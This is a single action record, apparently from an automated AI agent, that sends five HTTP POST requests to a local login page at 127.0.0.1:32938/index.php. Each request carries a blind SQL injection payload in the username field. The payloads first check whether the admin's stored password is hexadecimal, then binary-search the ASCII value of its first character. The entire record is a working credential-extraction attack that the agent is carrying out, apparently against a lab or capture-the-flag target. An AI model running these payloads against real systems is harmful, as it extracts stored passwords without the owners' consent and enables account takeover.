# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"is_hex32","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin') REGEXP '^[0-9a-f]+$' -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"判断 password 是否全为十六进制字符","tool_name":"do_http_request"},{"identifier":"c1_gt87","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))\u003e87 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"第1字符 ASCII\u003e87","tool_name":"do_http_request"},{"identifier":"c1_gt95","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))\u003e95 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"第1字符 ASCII\u003e95","tool_name":"do_http_request"},{"identifier":"c1_gt99","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))\u003e99 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"第1字符 ASCII\u003e99","tool_name":"do_http_request"},{"identifier":"c1_gt101","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))\u003e101 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"第1字符 ASCII\u003e101","tool_name":"do_http_request"}],"identifier":"probe_hash_format"}
```

